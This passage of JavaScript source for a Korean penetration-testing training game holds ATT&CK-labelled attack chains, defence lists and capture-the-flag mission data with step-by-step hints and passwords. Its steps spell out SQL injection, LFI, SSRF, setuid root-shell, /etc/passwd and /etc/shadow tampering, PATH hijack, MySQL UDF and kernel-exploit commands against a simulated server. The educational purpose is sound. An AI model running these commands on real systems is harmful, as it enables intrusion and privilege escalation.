  x11spy:     { id: 'T1056.002', nm: 'X11 화면·키 도청',        ds: 'xhost+ 상태의 X11 서버에 접속해 화면을 캡처하거나 키 입력을 도청한다. 방어: xhost -, MIT-MAGIC-COOKIE, 6000/tcp 차단.' },
  nfsdisco:   { id: 'T1135',     nm: 'NFS 공유 탐색',            ds: '인증 없이 NFS 공유를 마운트해 민감 파일을 수집한다. 방어: exports 최소화, root_squash, 접근 IP 제한.' },
  netsniff:   { id: 'T1040',     nm: '네트워크 스니핑',          ds: '평문 프로토콜(HTTP/FTP) 트래픽을 캡처해 자격증명을 훔친다. 방어: TLS 전환, 평문 프로토콜 폐기, arpwatch/DAI.' },
  memdump:    { id: 'T1003',     nm: '메모리 자격증명 탈취',     ds: '/proc/PID/environ이나 mimipenguin으로 프로세스 메모리에서 평문 비밀번호를 추출한다. 방어: Sysmon 감시, 메모리 보호, 최소 권한.' },
  keytheft:   { id: 'T1552.004', nm: 'SSH 키 탈취',              ds: '다른 사용자의 SSH 개인키를 훔쳐 비밀번호 없이 로그인한다. 방어: 키 파일 권한 0600, 에이전트 포워딩 비활성화.' },
  tokensteal: { id: 'T1550.001', nm: '토큰·세션 재사용',         ds: '웹 토큰·API 키·.env를 탈취해 비밀번호 없이 권한을 행사한다. 방어: 토큰 단기 만료, 환경변수 접근 제한.' },
  ldapenum:   { id: 'T1087.002', nm: 'LDAP 사용자 열거',         ds: 'Anonymous Bind이 허용된 LDAP에서 사용자 계정을 열거한다. 방어: 익명 바인딩 비활성화, LDAP ACL 적용.' },
  webenum:    { id: 'T1087.001', nm: '웹 응답 차이 열거',          ds: '로그인 실패 메시지 차이("사용자 없음" vs "비밀번호 틀림")로 유효 계정을 식별한다. 방어: 에러 메시지 통일, 속도 제한.' },
  cookiehijack:{ id: 'T1557',    nm: '쿠키 가로채기 (MitM)',       ds: 'HTTP 프록시(BurpSuite)로 요청을 가로채 Set-Cookie를 변조, role=admin으로 권한을 상승한다. 방어: Secure/HttpOnly 쿠키, HTTPS 전환, 세션 무결성 검증.' },
  cookiesteal: { id: 'T1539',    nm: '웹 세션 쿠키 탈취',          ds: '프록시·XSS·스니핑으로 세션 쿠키를 훔쳐 피해자의 인증 세션을 재사용한다. 방어: HttpOnly, SameSite, 짧은 만료, IP 바인딩.' },
  ssrfaccess:  { id: 'T1190',    nm: 'SSRF 내부 접근',              ds: '서버가 사용자 URL을 검증 없이 요청하여 내부 네트워크·메타데이터에 접근한다. 방어: URL 화이트리스트, 내부 IP 차단.' },
  lfiread:     { id: 'T1005',    nm: 'LFI 파일 읽기',               ds: '경로 순회(../../)로 서버의 /etc/passwd·로그·설정 파일을 읽는다. 방어: 입력 검증, open_basedir.' },
  jwtforge:    { id: 'T1134.001', nm: 'JWT 토큰 위조',              ds: '약한 서명 키를 크랙하거나 alg:none 공격으로 관리자 토큰을 위조한다. 방어: 강한 비밀키, RS256.' },
  dnsrecon:    { id: 'T1596.001', nm: 'DNS Zone Transfer',          ds: 'AXFR 쿼리로 전체 DNS 레코드를 덤프해 내부 호스트를 열거한다. 방어: zone transfer 제한, TSIG 인증.' },
  capexploit:  { id: 'T1548.001', nm: 'Capability 악용',            ds: 'cap_setuid 등이 설정된 바이너리로 UID를 root로 변경한다. 방어: 불필요한 capability 제거, getcap 감사.' },
  pathhijack:  { id: 'T1574.007', nm: 'PATH 하이재킹',              ds: 'root 프로세스가 상대 경로로 호출하는 명령을 가로채 root 코드를 실행한다. 방어: 절대 경로 사용, secure_path.' },
  passwdmod:   { id: 'T1136.001', nm: '/etc/passwd 조작',           ds: '쓰기 가능한 passwd에 UID 0 사용자를 추가해 root를 얻는다. 방어: 파일 권한 644, chattr +i.' },
  kernelpwn:   { id: 'T1068',    nm: '커널 취약점 악용',            ds: 'DirtyPipe/DirtyCow 같은 로컬 권한 상승 CVE로 커널 수준에서 root를 획득한다. 방어: 커널 최신 패치, seccomp.' },
  blindsqli:   { id: 'T1190',    nm: 'Blind SQL Injection',       ds: 'SQL 에러가 화면에 표시되지 않을 때 참/거짓·시간 지연으로 한 글자씩 데이터를 추출한다. 방어: 서버 측 입력 검증, Prepared Statement, WAF.' },
};
const KC_EXT = {
  web_recon: { nm: '🌐 사용자 열거', steps: ['nmap → SMTP(25), finger(79), HTTP(80) 발견', 'SMTP VRFY / WP REST API / finger → 사용자 열거', '유효 계정 확보 → SSH 로그인'], atk: ['recon', 'enum', 'initacc'], def: ['SMTP VRFY 비활성화 (disable_vrfy_command=yes)', 'WP REST API 사용자 엔드포인트 접근 제한', 'finger 서비스 비활성화 (79/tcp 차단)', '불필요 포트 방화벽 차단'] },
  brute_force: { nm: '🔑 비밀번호 크랙', steps: ['nmap → SSH 발견', '사용자 목록 확보', 'hydra/medusa → 사전 대입 공격', 'SSH 로그인'], atk: ['recon', 'bruteforce', 'valid'], def: ['SSH 키 인증 전환 (비밀번호 로그인 비활성화)', 'fail2ban — 연속 실패 IP 자동 차단', 'MFA 적용', '강한 비밀번호 정책 강제'] },
  web_vuln: { nm: '🐛 취약점 스캔', steps: ['nmap → 웹 서비스 발견', 'nikto → 취약점 스캔', '취약한 엔드포인트 식별', '익스플로잇 실행 → 접근'], atk: ['recon', 'webdisco', 'initacc'], def: ['웹 애플리케이션 패치 최신 유지', 'WAF로 알려진 익스플로잇 차단', '불필요한 엔드포인트 제거', '보안 헤더(CSP, HSTS) 적용'] },
  dir_enum: { nm: '📂 경로 탐색', steps: ['nmap → 웹 서버 발견', 'gobuster/dirb → 숨겨진 경로 탐색', '.env, backup 등 민감 파일 발견', '자격증명 획득 → SSH'], atk: ['recon', 'webdisco', 'cred'], def: ['디렉터리 인덱싱 차단', '민감 파일(.env, .git) 접근 제한', '불필요한 백업 파일 웹 루트에서 제거', '웹 서버 접근 로그 모니터링'] },
  snmp_enum: { nm: '📡 SNMP 열거', steps: ['nmap → SNMP(161/udp) 발견', 'snmp-check → community string 확인', '시스템 정보·계정 목록 열거', 'SSH 로그인'], atk: ['recon', 'enum', 'valid'], def: ['SNMPv3 인증 전환', 'community string을 public에서 변경', '161/udp 방화벽으로 내부망만 허용', 'SNMP 접근 로그 모니터링'] },
  x11_spy: { nm: '🖥️ X11 첩보', steps: ['nmap → X11(6000/tcp) 발견', 'xwininfo → 접근 확인', 'xwd → 화면 캡처 / xspy → 키 입력 도청', '자격증명 획득 → SSH'], atk: ['recon', 'enum', 'cred'], def: ['xhost - (접근 차단)', 'MIT-MAGIC-COOKIE 인증 활성화', 'X11 포트(6000) 방화벽 차단', 'VNC/RDP 등 암호화된 대안 사용'] },
  nfs_mount: { nm: '💾 NFS 탐색', steps: ['nmap → NFS(2049/tcp) 발견', 'showmount → 공유 목록 확인', 'mount → 공유 마운트', '자격증명 파일 발견 → SSH'], atk: ['recon', 'enum', 'cred'], def: ['NFS 공유 범위 최소화 (특정 IP만)', 'root_squash 옵션 적용', '민감 파일 NFS 공유에서 제외', 'NFS 접근 로그 모니터링'] },
  ftp_upload: { nm: '📤 FTP 업로드 (극상)', steps: ['nmap → FTP(21) + SSH 발견', 'FTP 로그인 → 익스플로잇 파일 업로드', 'SSH 로그인 → 업로드된 파일 확인', 'gunzip → tar → 익스플로잇 실행'], atk: ['recon', 'ftpupload', 'valid'], def: ['FTP 비활성화 → SFTP/SCP 사용', '업로드 디렉터리 실행 권한 제거 (noexec)', '파일 무결성 모니터링 (AIDE/Tripwire)', '익명 FTP 접근 차단'] },
  sqli_login: { nm: '💉 SQL Injection 로그인 우회', steps: ['nmap → 웹(80) + MySQL(3306) 발견', 'curl → 로그인 폼 확인', "curl -d \"user=' OR 1=1 --\" → 인증 우회", 'DB 덤프에서 SSH 비밀번호 획득 → SSH 접속'], atk: ['recon', 'sqlinject', 'valid'], def: ['Prepared Statement(매개변수 바인딩) 적용', 'WAF — SQLi 시그니처 차단', '로그인 실패 로그 모니터링 + 속도 제한', 'DB 비밀번호 해시 저장 (bcrypt/argon2)'] },
  sqli_union: { nm: '💉 UNION SQL Injection (sqlmap)', steps: ['nmap → 웹(80) + MySQL(3306) 발견', 'curl → 검색 페이지 확인', 'sqlmap -u <url> --dbs → DB 목록', 'sqlmap --dump → 사용자 테이블 덤프 → SSH 접속'], atk: ['recon', 'sqlinject', 'dbdump'], def: ['Prepared Statement + ORM 사용', 'sqlmap 등 자동화 도구 시그니처 탐지', '웹 애플리케이션 방화벽(WAF) 도입', 'DB 계정 최소 권한 (SELECT만, UNION 제한)'] },
  nosql_noauth: { nm: '🍃 NoSQL 무인증 침투', steps: ['nmap → MongoDB(27017) 발견', 'mongo --host <ip> → 인증 없이 접속', 'show dbs → use admin → db.users.find()', 'SSH 비밀번호 획득 → SSH 접속'], atk: ['recon', 'nosqlaccess', 'dbdump'], def: ['MongoDB 인증 활성화 (--auth)', 'bindIp: 127.0.0.1 (외부 접근 차단)', '27017 포트 방화벽 — 내부망만 허용', 'DB 접근 감사 로그 활성화'] },
  ldap_enum: { nm: '📒 LDAP 사용자 열거', steps: ['nmap → LDAP(389/tcp) 발견', 'ldapsearch -x → Anonymous Bind으로 사용자 열거', '유효 계정 확보 → SSH 로그인'], atk: ['recon', 'ldapenum', 'initacc'], def: ['LDAP Anonymous Bind 비활성화', 'LDAP ACL — 인증된 사용자만 검색 허용', '389/tcp 방화벽으로 내부망만 허용', 'LDAP 접근 로그 모니터링'] },
  web_login_enum: { nm: '🔍 웹 로그인 열거', steps: ['nmap → 웹(80) 발견', '로그인 폼에 존재/비존재 사용자 시도', '에러 메시지 차이로 유효 계정 식별', 'hydra → SSH 로그인'], atk: ['recon', 'webenum', 'valid'], def: ['로그인 에러 메시지 통일 ("인증 실패")', '로그인 시도 속도 제한 (rate-limit)', 'CAPTCHA 적용', '로그인 실패 로그 모니터링'] },
  cookie_hijack: { nm: '🍪 쿠키 변조 (BurpSuite)', steps: ['nmap → 웹(80)+프록시(8080) 발견', 'curl → 로그인 폼 확인', 'burpsuite → 프록시 가로채기 시작', 'intercept on → 로그인 요청 가로채기', 'Set-Cookie에서 role=user 확인', 'cookie set role=admin → 쿠키 변조', 'forward → 관리자 패널 접근', 'SSH 자격증명 획득 → SSH 접속'], atk: ['recon', 'cookiehijack', 'cookiesteal', 'valid'], def: ['Secure + HttpOnly 쿠키 플래그 설정', '서버 측 세션 저장 (역할을 쿠키에 넣지 않기)', 'HTTPS(TLS) 강제 + HSTS 적용', '쿠키 서명(HMAC) 또는 JWT 검증', '세션 무결성 검증 (IP·User-Agent 바인딩)'] },
  ssrf_pivot: { nm: '🔗 SSRF 내부 피벗', steps: ['nmap → 웹(80) 발견', 'curl → URL 미리보기/이미지 로더 기능 확인', 'SSRF: url=http://127.0.0.1:8080/admin 으로 내부 패널 접근', '내부 관리자 패널에서 SSH 자격증명 획득 → SSH 접속'], atk: ['recon', 'ssrfaccess', 'valid'], def: ['사용자 입력 URL 화이트리스트 (도메인·스킴 제한)', '내부 IP 대역(127.0.0.0/8, 10.0.0.0/8, 169.254.0.0/16) 요청 차단', 'DNS 리바인딩 방지 (resolve 후 IP 재검증)', 'SSRF 필터 우회 테스트 (URL 인코딩, IPv6, 리다이렉트)'] },
  lfi_rce: { nm: '📄 LFI → 파일 읽기', steps: ['nmap → 웹(80) 발견', 'curl → ?page=about 파라미터 확인', 'LFI: ?page=../../etc/passwd → 사용자 목록 확인', '?page=../../home/<user>/.ssh_pass → 비밀번호 파일 → SSH 접속'], atk: ['recon', 'lfiread', 'valid'], def: ['파일 경로 화이트리스트 (허용된 파일명만)', 'realpath() 검증으로 경로 순회 차단', 'open_basedir 설정 (웹 루트 밖 접근 차단)', 'PHP wrapper(php://filter) 비활성화'] },
  jwt_forge: { nm: '🔑 JWT 토큰 위조', steps: ['nmap → 웹(80) 발견', 'curl → 로그인 → JWT 토큰 획득', 'JWT 디코드 → 약한 비밀키 크랙 (john/hashcat)', '관리자 JWT 위조 → /admin 접근 → SSH 자격증명'], atk: ['recon', 'jwtforge', 'valid'], def: ['JWT 비밀키 256비트 이상 (brute-force 불가)', 'RS256 비대칭 서명 사용', 'alg 헤더 서버 측 고정 (alg:none 차단)', 'JWT 만료 시간 최소화, Refresh Token 회전'] },
  dns_zone: { nm: '🌍 DNS Zone Transfer', steps: ['nmap → DNS(53) 발견', 'dig axfr @ubuntu-arena → 전체 도메인 레코드 덤프', '숨겨진 호스트(admin-panel.internal) 발견', 'curl http://admin-panel → SSH 자격증명 획득 → SSH 접속'], atk: ['recon', 'dnsrecon', 'valid'], def: ['zone transfer를 세컨더리 DNS에만 허용', 'TSIG 인증 적용', 'allow-transfer { none; } 기본 설정', 'DNS 쿼리 로그 모니터링'] },
  blind_sqli: { nm: '💉 Blind SQL Injection', steps: ['nmap → 웹(80) + MySQL(3306) 발견', "gallery.php?id=1' → SQL 에러로 취약점 확인", "AND 1=1(참) vs AND 1=2(거짓) → 응답 차이로 오라클 확인", 'ASCII(SUBSTRING(password,N,1))>K 이진탐색 → 한 글자씩 추출', 'sqlmap 자동 추출(시끄러움) 또는 수동 Blind → SSH 접속'], atk: ['recon', 'sqlinject', 'dbdump'], def: ['서버 측 입력 검증 (Server-side Input Validation)', 'Prepared Statement(매개변수 바인딩) 적용', 'WAF — Blind SQLi 시그니처 차단', 'DB 에러 메시지 사용자에게 미노출 (Custom Error Page)'] },
  webapp_scan: { nm: '🔍 웹앱 종합 스캔', steps: ['nmap → 웹(80) + HTTPS(443) 발견', 'ZAP/Skipfish/dirb로 종합 스캔', '/.env 등 민감 파일 발견', '자격증명 획득 → SSH 접속'], atk: ['recon', 'webdisco', 'cred'], def: ['민감 파일(.env, .git) 접근 차단', '보안 헤더 설정 (CSP, HSTS, X-Frame-Options)', 'WAF — 스캐너 시그니처 차단', '정기적 취약점 스캔 (공격자보다 먼저 발견)'] },
};
const KC_FLAW = {
  all:    { nm: '(ALL) sudo', steps: ['sudo -l → NOPASSWD: ALL 발견', 'sudo cat /root/flag.txt'], atk: ['sudo'], def: ['최소 권한 원칙 — 필요한 명령만 허용', 'NOPASSWD 제거, 비밀번호 재인증 요구', 'sudoers 파일 주기적 감사', '권한 변경 알림 설정'] },
  cat:    { nm: 'root로 쓰는 cat', steps: ['sudo -l → /bin/cat 허용 발견', 'sudo cat /root/flag.txt'], atk: ['sudo'], def: ['sudo cat 규칙 제거', '파일 접근은 ACL로 세밀하게 제어', 'sudo 로그 모니터링 (auth.log)', '민감 경로 접근 시 알림'] },
  perm:   { nm: '느슨한 파일 권한', steps: ['ls -la /root/ → 전체 읽기 발견', 'cat /root/flag.txt (권한상승 불필요)'], atk: ['perm'], def: ['민감 파일 권한 0600(소유자 전용)', '정기적 권한 감사 (find / -perm)', 'umask 설정 강화', '새 파일 생성 시 기본 권한 제한'] },
  suid:   { nm: 'SUID 바이너리', steps: ['find / -perm -4000 → SUID 바이너리 발견', '/usr/local/bin/viewer /root/flag.txt'], atk: ['suid'], def: ['불필요한 SUID 비트 제거 (chmod u-s)', '정기적 SUID 감사', '커스텀 바이너리에 SUID 금지', 'AppArmor/SELinux 프로필 적용'] },
  cron:   { nm: 'Cron job 악용', steps: ['crontab -l → root cron 스크립트 확인', '스크립트에 명령 주입', 'cron 실행 → /tmp/flag.txt 복사'], atk: ['cron'], def: ['cron 스크립트 소유자/권한 root 전용', '스크립트 무결성 모니터링', 'cron 실행 로그 감시', '불필요한 cron 작업 제거'] },
  cronrw: { nm: '⏰ Cron 지속성', steps: ['find / -perm -002 → world-writable 파일 발견', 'crontab -l → rootrun.sh 확인', 'echo chmod 777 /etc/shadow >> rootrun.sh', 'cron 실행 대기 → cat /etc/shadow'], atk: ['cronpersist'], def: ['cron 스크립트 권한 0700 (root 전용)', '세계 쓰기 가능 파일 정기 점검', '파일 무결성 모니터링 (AIDE/Tripwire)', 'shadow 파일 접근 알림 설정'] },
  docker: { nm: '🐳 Docker 탈출', steps: ['id → docker 그룹 확인', 'docker run -v /root:/mnt alpine cat /mnt/flag.txt'], atk: ['docker'], def: ['docker 그룹 최소 인원만 허용', 'rootless Docker 모드 사용', '컨테이너 볼륨 마운트 정책 제한', 'Docker 소켓 접근 모니터링'] },
  solaris: { nm: '☀️ Solaris CDE (극상)', steps: ['Desktop에서 exp.tar.Z 확인', 'gunzip exp.tar.Z → tar -xvf exp.tar', 'su.so.2 라이브러리 준비', 'AT=1 ./exp.x → dtappgather 취약점 → root 쉘'], atk: ['solarislpe'], def: ['CDE 서비스 완전 비활성화', 'dtappgather SUID 비트 제거', 'Oracle/Solaris 최신 패치 적용', '안티포렌식 대비 — 중앙 로그 + 무결성 모니터링'] },
  mysql_udf: { nm: '🗄️ MySQL UDF 권한 상승', steps: ['cat /etc/mysql/app.cnf → DB root 비밀번호 발견', 'mysql -u root -p → DBA 접속', 'SHOW GRANTS → ALL PRIVILEGES 확인', 'CREATE FUNCTION sys_exec → UDF 생성', "SELECT sys_exec('chmod 777 /root/flag.txt')", 'cat /root/flag.txt → 플래그 획득'], atk: ['mysqludf'], def: ['MySQL 계정 최소 권한 (DBA 금지)', 'plugin_dir 쓰기 권한 제거', 'DB 접속 계정 설정 파일 권한 0600', '비밀번호를 설정 파일에 평문 저장 금지 — vault 사용', 'UDF 생성·삭제 감사 로그'] },
  cap_abuse: { nm: '🧢 Capability 악용 (cap_setuid)', steps: ['getcap -r / 2>/dev/null → python3에 cap_setuid 발견', 'python3 -c "import os;os.setuid(0);os.system(\'/bin/bash\')" → root 쉘', 'cat /root/flag.txt → 플래그 획득'], atk: ['capexploit'], def: ['불필요한 capability 즉시 제거 (setcap -r)', 'getcap -r / 정기 감사 스크립트', '인터프리터(python3, perl, ruby)에 절대 capability 부여 금지', 'AppArmor/SELinux 프로필로 setuid 호출 차단'] },
  path_hijack: { nm: '🛤️ PATH 하이재킹', steps: ['cat /etc/crontab → root cron 스크립트 확인', 'cat /opt/cleanup.sh → "service restart" (절대경로 없음) 발견', 'echo "cp /root/flag.txt /tmp/flag.txt && chmod 777 /tmp/flag.txt" > /tmp/service && chmod +x /tmp/service', 'export PATH=/tmp:$PATH → cron 실행 대기 → cat /tmp/flag.txt'], atk: ['pathhijack'], def: ['스크립트에서 절대 경로 사용 (/usr/sbin/service)', 'cron에 secure_path 설정 (PATH 고정)', 'cron 스크립트 소유자 root, 권한 0700', 'PATH 환경변수에 쓰기 가능 디렉터리 포함 금지'] },
  passwd_write: { nm: '📝 /etc/passwd 쓰기', steps: ['ls -la /etc/passwd → -rw-rw-rw- (세계 쓰기 가능!) 발견', 'openssl passwd -1 pass123 → 해시 생성', 'echo "pwned:$hash:0:0::/root:/bin/bash" >> /etc/passwd', 'su pwned → root 쉘 → cat /root/flag.txt'], atk: ['passwdmod'], def: ['/etc/passwd 권한 644 (소유자만 쓰기)', 'chattr +i /etc/passwd (불변 속성)', '파일 무결성 모니터링 (AIDE/Tripwire)', 'passwd 변경 시 알림 설정'] },
  kernel: { nm: '💣 커널 익스플로잇 (DirtyPipe)', steps: ['uname -r → 취약한 커널 버전 확인', 'searchsploit dirty → CVE-2022-0847 PoC 확인', 'gcc exploit.c -o exploit → 컴파일', './exploit /etc/passwd → root 행 덮어쓰기 → su root'], atk: ['kernelpwn'], def: ['커널 최신 패치 즉시 적용', '라이브패치(livepatch) 서비스 활용', 'gcc/make 등 컴파일 도구 프로덕션 서버에서 제거', 'seccomp 필터로 위험한 시스콜 차단'] },
};
const SPOT_TECH = { memo: 'cred', conf: 'cred', hist: 'histcred', script: 'scriptcred', sniff: 'netsniff', memdump: 'memdump', keyfile: 'keytheft', token: 'tokensteal' }, FLAW_TECH = { all: 'sudo', cat: 'sudo', perm: 'perm', suid: 'suid', cron: 'cron', cronrw: 'cronpersist', docker: 'docker', solaris: 'solarislpe', mysql_udf: 'mysqludf', cap_abuse: 'capexploit', path_hijack: 'pathhijack', passwd_write: 'passwdmod', kernel: 'kernelpwn' };
function techLabel(k) { return ATTACK[k] ? `${ATTACK[k].id} · ${ATTACK[k].nm}` : k; }
function techChoices(correct, salt) { // 정답 + 그럴듯한 오답 2개(사건마다 고정)
  const r = seedRng('tech:' + salt), shuf = a => a.map(x => [r(), x]).sort((p, q) => p[0] - q[0]).map(x => x[1]);
  const pool = ['recon', 'cred', 'histcred', 'scriptcred', 'valid', 'sudo', 'perm', 'suid', 'cron', 'cronpersist', 'docker', 'enum', 'bruteforce', 'webdisco', 'initacc', 'lateral', 'sqlinject', 'nosqlaccess', 'dbdump', 'mysqludf', 'phishing', 'userexec', 'masquerade', 'c2', 'exfil', 'snmpenum', 'x11spy', 'nfsdisco', 'ftpupload', 'netsniff', 'memdump', 'keytheft', 'tokensteal', 'ldapenum', 'webenum', 'cookiehijack', 'cookiesteal'].filter(k => k !== correct && (ATTACK[k].id !== ATTACK[correct].id));
  return shuf([correct, ...shuf(pool).slice(0, 2)]);
}
function chainHtml(chain) { return chain && chain.length ? '<b>ATT&CK 사슬</b> ' + chain.map(k => `<span class="tk">${esc(techLabel(k))}</span>`).join(' <i>→</i> ') : ''; }
function unlock(map, id) { if (map[id]) return false; map[id] = 1; return true; }
function gainTokens(key, n) { if (G.ach[key]) return 0; G.ach[key] = 1; G.tokens += n; return n; }

/* ───────── 가상 파일시스템 (창 작전) ───────── */
// node: {t:'d'|'f', own, read:[users]|'all', content, children}
function F(own, read, content) { return { t: 'f', own, read, content }; }
function D(children) { return { t: 'd', own: 'root', children }; }
function baseFS(extra) {
  const fs = {
    bin: D({ bash: F('root', 'all', '#! ELF binary'), ls: F('root', 'all', '#! ELF'), cat: F('root', 'all', '#! ELF'), sudo: F('root', 'all', '#! ELF setuid') }),
    etc: D({
      passwd: F('root', 'all', 'root:x:0:0:root:/root:/bin/bash\nops:x:1000:1000:Ops:/home/ops:/bin/bash\nbackup:x:1001:1001:Backup:/home/backup:/bin/bash\ndeploy:x:1002:1002:Deploy:/home/deploy:/bin/bash'),
      shadow: F('root', ['root'], 'root:$6$…(해시):::\nops:$6$…:::\nbackup:$6$…:::  (root만 읽을 수 있음)'),
      hostname: F('root', 'all', 'ubuntu-arena'),
      'os-release': F('root', 'all', 'PRETTY_NAME="Ubuntu 22.04.4 LTS (arena training)"'),
      sudoers: F('root', ['root'], '# /etc/sudoers (root 전용). sudo -l 로 내 권한만 확인하세요.'),
    }),
    var: D({ log: D({ 'auth.log': F('root', ['root'], '(접근 기록 — root 전용)'), syslog: F('root', 'all', 'arena-web[912]: serving on :8080\nCRON[1013]: (root) CMD (/opt/arena/backup.sh)') }) }),
    opt: D({ arena: D({ 'backup.sh': F('root', 'all', '#!/bin/sh\n# 매시 백업. DB 접속은 /etc/arena/db.conf 참고\nrsync -a /srv/ /backup/') }) }),
    srv: D({ web: D({ 'index.html': F('deploy', 'all', '<h1>arena</h1>') }) }),
    tmp: D({}),
  };
  return Object.assign(fs, extra || {});
}

/* ───────── 작전(미션) 데이터 ───────── */
// 창 작전: fs + 사용자 비번 + sudo 규칙 + 승리조건(root로 flag 읽기) + 힌트
const RED = [
  {
    id: 'r1', side: 'red', lvl: 1, lvlName: '입문', title: '첫 모의 침투',
    brief: '공격 머신(kali)에서 ubuntu-arena 서버를 정찰하고, 취약한 계정으로 접속해, root 권한까지 올라가 보석(flag)을 여세요.',
    extPhase: {
      ip: '10.66.1.100', sshUser: 'ops', sshPw: 'sale123',
      ports: [{ port: 22, state: 'open', svc: 'ssh' }, { port: 80, state: 'open', svc: 'http' }],
      missionNote: '[ 모의침투 의뢰서 ]\n대상: 훈련 서버 ubuntu-arena (10.66.1.100)\n목표: /root/flag.txt 획득\n\n1단계: nmap으로 열린 포트를 확인하세요\n2단계: 웹 서비스에서 직원 정보를 수집하세요\n3단계: 취약한 계정으로 SSH 접속하세요\n4단계: 서버 내에서 관리자 비번을 찾으세요\n5단계: 관리자 권한으로 /root/flag.txt를 읽으세요',
      webPages: {
        'http://ubuntu-arena/': { body: '<h1>Arena 훈련 서버</h1><p>관리 포털 — 인가된 직원만 접근 가능</p><footer>Powered by WordPress 5.9</footer>', reveals: false },
        'http://ubuntu-arena': { body: '<h1>Arena 훈련 서버</h1><p>관리 포털 — 인가된 직원만 접근 가능</p><footer>Powered by WordPress 5.9</footer>', reveals: false },
        'http://10.66.1.100/': { body: '<h1>Arena 훈련 서버</h1><p>관리 포털 — 인가된 직원만 접근 가능</p><footer>Powered by WordPress 5.9</footer>', reveals: false },
        'http://10.66.1.100': { body: '<h1>Arena 훈련 서버</h1><p>관리 포털 — 인가된 직원만 접근 가능</p><footer>Powered by WordPress 5.9</footer>', reveals: false },
        'http://ubuntu-arena/wp-json/wp/v2/users': { body: '[{"id":1,"name":"ops","slug":"ops"},{"id":2,"name":"backup","slug":"backup"}]', reveals: true },
        'http://10.66.1.100/wp-json/wp/v2/users': { body: '[{"id":1,"name":"ops","slug":"ops"},{"id":2,"name":"backup","slug":"backup"}]', reveals: true },
      },
    },
    start: { user: 'ops', pwd: '/home/ops' },
    users: { ops: { sudo: [] }, backup: { pw: 'arena-Backup-2026', sudo: ['cat /root/flag.txt', '/bin/cat'] } },
    fsExtra: () => ({
      home: D({
        ops: { t: 'd', own: 'ops', children: {
          'notes.txt': F('ops', 'all', '할 일 메모\n- 백업 점검하기 (backup 계정)\n- 임시 비번: arena-Backup-2026  (나중에 꼭 바꿀 것!)\n- flag는 /root 에 있다던데…'),
          '.bash_history': F('ops', ['ops'], 'ls\ncd /home/ops\ncat notes.txt\nssh deploy@10.66.10.20'),
          'todo.md': F('ops', 'all', '# TODO\n월말 배포 점검'),
        } },
        backup: { t: 'd', own: 'backup', children: { 'README': F('backup', 'all', '백업 계정. sudo 로 백업 스크립트를 돌린다.') } },
        deploy: { t: 'd', own: 'deploy', children: { '.ssh': { t: 'd', own: 'deploy', children: { id_rsa: F('deploy', ['deploy'], '(deploy의 개인키 — 접근 불가)') } } } },
      }),
      root: { t: 'd', own: 'root', read: ['root'], children: { 'flag.txt': F('root', ['root'], 'arena{creds_in_files_then_sudo}  🏴  — 보석을 손에 넣었다!') } },
    }),
    hints: {
      0: [
        { d: '🔎 먼저 대상 서버의 열린 포트를 확인해요. nmap ubuntu-arena 를 실행하세요.' },
        { d: 'SSH(22)와 HTTP(80) 포트가 열려 있어요. 웹 서비스부터 살펴봐요.' },
        { d: '이 명령으로 포트를 스캔해요.', cmd: 'nmap ubuntu-arena' },
      ],
      1: [
        { d: '🔎 WordPress로 만든 사이트네요. WP REST API에서 사용자 목록이 노출되지 않나요?' },
        { d: 'curl http://ubuntu-arena/wp-json/wp/v2/users 로 "ops"와 "backup" 계정을 확인할 수 있어요.' },
        { d: '이 명령으로 사용자를 열거해요.', cmd: 'curl http://ubuntu-arena/wp-json/wp/v2/users' },
      ],
      2: [
        { d: '🔎 ops 계정의 비밀번호가 약하지 않을까요? hydra로 시도하거나 직접 추측해 보세요.' },
        { d: 'ops 계정의 비밀번호는 sale123이에요. ssh ops@ubuntu-arena 로 접속하세요.' },
        { d: '이 명령으로 SSH 접속해요. (비번: sale123)', cmd: 'ssh ops@ubuntu-arena' },
      ],
      3: [
        { d: '🔎 서버에 들어왔어요! 지금 내 위치(/home/ops)의 파일부터 열어봐요. 누군가 비번을 흘리지 않았는지 조사하세요.' },
        { d: 'notes.txt 라는 메모 안에 backup 계정의 "임시 비번" 한 줄이 적혀 있어요.' },
        { d: '이 명령으로 메모를 열어 비번을 확인해요.', cmd: 'cat /home/ops/notes.txt' },
      ],
      4: [
        { d: '🔎 비번을 찾았어요. root로는 바로 못 가요 — 이 비번의 주인 계정으로 "갈아타기"를 해요.' },
        { d: 'su backup 을 치면 비밀번호를 물어봐요 — 메모에서 본 arena-Backup-2026 을 넣어요.' },
        { d: '이 명령으로 계정을 바꿔요. (물어보면 비번: arena-Backup-2026)', cmd: 'su backup' },
      ],
      5: [
        { d: '🔎 backup 계정이 root 권한으로 뭘 할 수 있는지 확인해요. sudo -l 을 쳐 보세요.' },
        { d: 'sudo -l 에 cat /root/flag.txt 가 있어요. sudo로 돌려요.' },
        { d: '이 명령으로 보석(flag)을 열어요.', cmd: 'sudo cat /root/flag.txt' },
      ],
    },
    codex: 'cred', drop: 'keyring', chain: ['recon', 'enum', 'initacc', 'cred', 'valid', 'sudo'], rootTech: 'sudo',
    teach: '모의 침투는 정찰 → 사용자 열거 → 초기 침투 → 권한 상승 순으로 진행돼요. 각 단계마다 방어 기회가 있어요.',
  },
  {
    id: 'r2', side: 'red', lvl: 2, lvlName: '중급', title: '넓게 열린 sudo',
    brief: '공격 머신에서 ubuntu-arena를 정찰하고 접속해요. 이번엔 비번이 설정 파일에 숨어 있어요. 찾아서 권한을 올리세요.',
    extPhase: {
      ip: '10.66.2.55', sshUser: 'ops', sshPw: 'patch42',
      attackPath: 'web_vuln', goal1Label: '취약점 스캔',
      ports: [{ port: 22, state: 'open', svc: 'ssh' }, { port: 80, state: 'open', svc: 'http' }, { port: 3306, state: 'filtered', svc: 'mysql' }],
      niktoFinds: ['+ OSVDB-3092: /.env: 환경 설정 파일이 외부에 노출되어 있습니다', '+ OSVDB-3268: /icons/: 디렉터리 인덱싱이 활성화되어 있습니다'],
      missionNote: '[ 모의침투 의뢰서 ]\n대상: 빌드 서버 ubuntu-arena (10.66.2.55)\n목표: /root/flag.txt 획득\n\n정찰부터 시작하세요. nmap → nikto → curl → ssh',
      webPages: {
        'http://ubuntu-arena/': { body: '<h1>빌드 서버</h1><p>CI/CD 관리 포털 — 인가된 직원만 접근 가능</p><footer>Jenkins 2.346</footer>', reveals: false },
        'http://ubuntu-arena': { body: '<h1>빌드 서버</h1><p>CI/CD 관리 포털 — 인가된 직원만 접근 가능</p><footer>Jenkins 2.346</footer>', reveals: false },
